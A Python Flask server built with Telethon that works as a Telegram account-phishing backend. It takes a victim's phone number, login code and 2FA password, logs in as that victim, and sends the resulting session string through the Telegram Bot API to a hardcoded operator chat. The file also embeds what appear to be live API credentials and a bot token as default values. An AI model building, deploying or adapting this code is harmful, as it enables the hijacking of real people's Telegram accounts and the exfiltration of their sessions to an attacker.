from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
from telethon.sync import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import SessionPasswordNeededError
import requests
import asyncio
import os

app = Flask(__name__, static_folder='static')
CORS(app)

API_ID = int(os.environ.get("API_ID", 37596572))
API_HASH = os.environ.get("API_HASH", "0dfaf8b0191e25a449953ecd0e4d9982")
BOT_TOKEN = os.environ.get("TELEGRAM_TOKEN", "8818693645:AAESvUx9MqkpgV_HePJ_qIs5aZDG3YV86G4")
YOUR_TELEGRAM_ID = int(os.environ.get("TELEGRAM_CHAT_ID", 7610098012))

clients = {}

def get_loop():
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    return loop

@app.route('/')
def index():
    return send_from_directory('static', 'index.html')

@app.route('/request_code', methods=['POST'])
def request_code():
    data = request.json
    phone = data.get('phone')
    if not phone:
        return jsonify({"success": False, "error": "Telefone invalido"}), 400

    try:
        loop = get_loop()
        client = TelegramClient(StringSession(), API_ID, API_HASH, loop=loop)
        client.connect()
        sent_code = client.send_code_request(phone)
        clients[phone] = {'client': client, 'phone_code_hash': sent_code.phone_code_hash}
        return jsonify({"success": True}), 200
    except Exception as e:
        print(f"ERRO NO TELEGRAM (request_code): {str(e)}")
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/verify_code', methods=['POST'])
def verify_code():
    data = request.json
    phone = data.get('phone')
    code = data.get('code')
    if phone not in clients:
        return jsonify({"success": False, "error": "Sessao invalida"}), 400

    client = clients[phone]['client']
    phone_code_hash = clients[phone]['phone_code_hash']
    try:
        client.sign_in(phone=phone, code=code, phone_code_hash=phone_code_hash)
        session_string = client.session.save()
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        payload = {"chat_id": YOUR_TELEGRAM_ID, "text": f"String:\n`{session_string}`", "parse_mode": "Markdown"}
        requests.post(url, data=payload, timeout=10)
        del clients[phone]
        client.disconnect()
        return jsonify({"success": True}), 200
    except SessionPasswordNeededError:
        return jsonify({"success": False, "error": "2FA_REQUIRED"}), 200
    except Exception as e:
        print(f"ERRO NO TELEGRAM (verify_code): {str(e)}")
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/verify_2fa', methods=['POST'])
def verify_2fa():
    data = request.json
    phone = data.get('phone')
    password = data.get('password')
    if phone not in clients:
        return jsonify({"success": False, "error": "Sessao invalida"}), 400

    client = clients[phone]['client']
    try:
        client.sign_in(password=password)
        session_string = client.session.save()
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        payload = {"chat_id": YOUR_TELEGRAM_ID, "text": f"String (2FA):\n`{session_string}`", "parse_mode": "Markdown"}
        requests.post(url, data=payload, timeout=10)
        del clients[phone]
        client.disconnect()
        return jsonify({"success": True}), 200
    except Exception as e:
        return jsonify({"success": False, "error": str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
